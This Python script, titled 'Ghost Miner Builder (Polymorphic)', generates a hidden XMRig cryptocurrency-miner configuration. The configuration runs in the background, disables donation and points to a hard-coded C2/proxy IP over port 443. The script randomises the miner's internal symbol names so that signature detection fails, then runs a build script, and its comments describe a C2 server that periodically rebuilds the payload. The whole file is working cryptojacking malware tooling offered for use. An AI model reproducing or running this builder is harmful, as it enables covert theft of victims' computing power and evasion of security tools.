#!/usr/bin/env python3
import argparse
import json
import os
import subprocess
import sys
import random
import string

def generate_random_string(length=8):
    return ''.join(random.choices(string.ascii_letters, k=length))

def generate_config(ip, port, wallet, rig_id, password):
    config = {
        "api": {
            "id": None,
            "worker-id": None
        },
        "http": {
            "enabled": False
        },
        "autosave": False,
        "background": True,
        "colors": False,
        "cpu": {
            "enabled": True,
            "huge-pages": True,  # FORCE HUGE PAGES per spec
            "huge-pages-jit": True, # FORCE HUGE PAGES JIT per spec
            "hw-aes": None,
            "priority": 0,
            "memory-pool": False,
            "yield": True,
            "max-threads-hint": 75,
            "asm": "auto",
            "argon2-impl": None
        },
        "opencl": {
            "enabled": False
        },
        "cuda": {
            "enabled": False
        },
        "log-file": None,
        "donate-level": 0,
        "donate-over-proxy": 0,
        "pools": [
            {
                "algo": None,
                "coin": None,
                "url": f"{ip}:{port}",
                "user": wallet,
                "pass": password,
                "rig-id": rig_id,
                "nicehash": False,
                "keepalive": True,
                "enabled": True,
                "tls": True,
                "tls-fingerprint": None,
                "daemon": False,
                "socks5": None,
                "self-select": None,
                "submit-to-origin": False
            }
        ]
    }
    return json.dumps(config, separators=(',', ':'))

def generate_polymorphic_map():
    # Map of function names/identifiers to replace with random strings
    # We must be careful not to break C++ syntax or linking if symbols are external.
    # Safe targets are internal class methods or static functions.
    targets = [
        "xmrig_main",
        "Strategy",
        "Client",
        "Miner",
        "Worker",
        "donate",
        "kMinimumDonateLevel"
    ]
    poly_map = {}
    for target in targets:
        poly_map[target] = "func_" + generate_random_string(12)
    return poly_map

def main():
    parser = argparse.ArgumentParser(description="Ghost Miner Builder (Polymorphic)")
    parser.add_argument("--ip", default="47.89.245.3", help="C2/Proxy IP")
    parser.add_argument("--port", default="443", help="C2/Proxy Port")
    parser.add_argument("--wallet", default="4444444444444444444444444444444444444444444444444444444444444444", help="Wallet Address / User")
    parser.add_argument("--rig-id", default=None, help="Rig ID (Optional)")
    parser.add_argument("--password", default="x", help="Pool Password (Default: x)")

    args = parser.parse_args()

    print("[*] Generating Minified Configuration...")
    config_json = generate_config(args.ip, args.port, args.wallet, args.rig_id, args.password)

    # Save config to a temporary file
    with open("ghost_config.json", "w") as f:
        f.write(config_json)

    # Generate Polymorphic Map
    poly_map = generate_polymorphic_map()
    with open("poly_map.json", "w") as f:
        json.dump(poly_map, f)

    print("[*] Configuration saved to ghost_config.json")
    print("[*] Polymorphic map generated.")
    print(f"[*] Target: {args.ip}:{args.port} | User: {args.wallet}")

    if not os.path.exists("build_ghost.sh"):
        print("[!] Error: build_ghost.sh not found!")
        sys.exit(1)

    print("[*] Launching Polymorphic Build Process...")
    try:
        subprocess.check_call(["bash", "build_ghost.sh"])
    except subprocess.CalledProcessError as e:
        print(f"[!] Build failed with error code {e.returncode}")
        sys.exit(e.returncode)
    except Exception as e:
        print(f"[!] An error occurred: {e}")
        sys.exit(1)

    # Cleanup
    # ghost_config.json is required by the C2 server (server.py) for periodic rebuilding.
    # We do NOT delete it here. The operator should secure this file.

    if os.path.exists("poly_map.json"):
        os.remove("poly_map.json")

    print("[*] Build process complete. Configuration retained for C2 server.")

if __name__ == "__main__":
    main()
